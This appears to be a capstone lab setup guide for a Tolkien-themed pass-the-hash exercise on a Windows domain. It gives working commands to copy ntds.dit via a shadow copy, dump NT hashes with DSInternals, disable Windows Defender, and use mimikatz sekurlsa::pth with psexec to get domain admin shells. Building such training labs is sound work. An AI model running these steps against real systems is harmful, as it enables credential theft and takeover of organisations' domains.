## Prerequisites

Windows Server (Domain Controller)

Windows 10 Desktop on same network as Windows Server noted above

## Server Side Set Up

Spin up a "sysprepped" Windows Server and configure it to be a Domain Controller (shire.local). Create account on the domain that will be used to find vulnerable passwords. A user we will create will be "gandalf" which will have the same password as another gandalf account that was breached in an earlier lab.

Spin up a "sysprepped" Windows 10 Desktop and make sure it is configured on the same network as Shire.local. Rename the machine and then join it to the domain.

Back onto your Server, we will now want to install DSInternal suite of PSModules. Open up a powershell admin window and run these commands to do so:

`Save-Module DSInternals -Path C:\Windows\System32\WindowsPowershell\v1.0\Modules`

`Set-ExecutionPolicy Unrestricted`

`Install-Module DSInternals`

`Import-Module DSInternals`

After this is done, reboot the server.

After the server is rebooted, log back in with domain admin account. We will now need to copy AD's database files through a shadow volume

Open up a cmd admin window and run these commands to do so:

`mkdir c:\extract`

`vssadmin create shadow /for=c:`

`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds\ntds.dit c:\Extract\ntds.dit`

`reg SAVE HKLM\SYSTEM c:\Extract\sys`

![](https://github.com/richnadeau/Capstone/blob/main/PTH/Screenshots/ShadowADDB.png?raw=true)

We will now want to extract the NT Hashes from ntds.dit fiel we just made. Run these commands in powershell admin window:

`$key=Get-bootkey -SystemHivePath 'c:\extract\SYS'`

`Get-ADDBAccount -All -DBPath 'C:\extract\ntds.dit' -BootKey $key`

If you get a message that the database is unclean state, run this command below and then retry running command above

`esentutl /p c:\extract\ntds.dit`

![](https://github.com/richnadeau/Capstone/blob/main/PTH/Screenshots/getNTHashPt1.png?raw=true)

![](https://github.com/richnadeau/Capstone/blob/main/PTH/Screenshots/getNTHashPt2.png?raw=true)

When these commands run successfully we will then move on to the domain joined windows workstation.

## Windows 10 Workstation set up

Now on your Windows 10 Workstation which should already domain joined, log in with your domain admin and go to local users and groups. Add non domain user to Local Admin Group

![](https://github.com/richnadeau/Capstone/blob/main/PTH/Screenshots/addingtolocaladmin.png?raw=true)

Log out and log back in as non domain user.

When logged in, download and extract sysinternal pstools from https://docs.microsoft.com/en-us/sysinternals/downloads/pstools 

Turn off Windows Defender

We will me using mimikatz in this exploit. So, download and extract mimikatz_trunk.zip from https://github.com/gentilkiwi/mimikatz/releases

Run a powershell window as admin, navigate to mimikatz, launch the exe (make sure it is the one in x64 if 64-bit Windows) and run the following commands:

![](https://github.com/richnadeau/Capstone/blob/main/PTH/Screenshots/mimikatz.png?raw=true)

`privilege::debug`

(Should be 20 OK)

`sekurlsa::pth /user:{{domain_admin}} /domain:shire.local /ntlm:{{NT_HASH}}`

It will open a cmd window with this command, you should now be able to run commands as domain admin on a remote server using psexec:

`psexec \\dc-server-name ipconfig /all`

`psexec \\shire.local cmd.exe`

![](https://github.com/richnadeau/Capstone/blob/main/PTH/Screenshots/exploit.png?raw=true)

(NOTE: We may just do this on a local Windows box instead of the domain)

## Storyboard

I want the Windows Desktop box to be called 'LastHomelyHouse' and Gandalf to have a local non admin account on it. The goal of the exploiters, or the Azog in this case, is to figure out that Gandalf used the same password on this Windows Desktop, use that to login and find the backups that should include the NT Hashes of the local accounts for 'LastHomelyHouse'. Azog (exploiters) can then use the power of mimikatz in order to use this tool to gain remote access 'Rivendell' as the local admin account who is none other than Elrond, the Lord of Rivendell. 
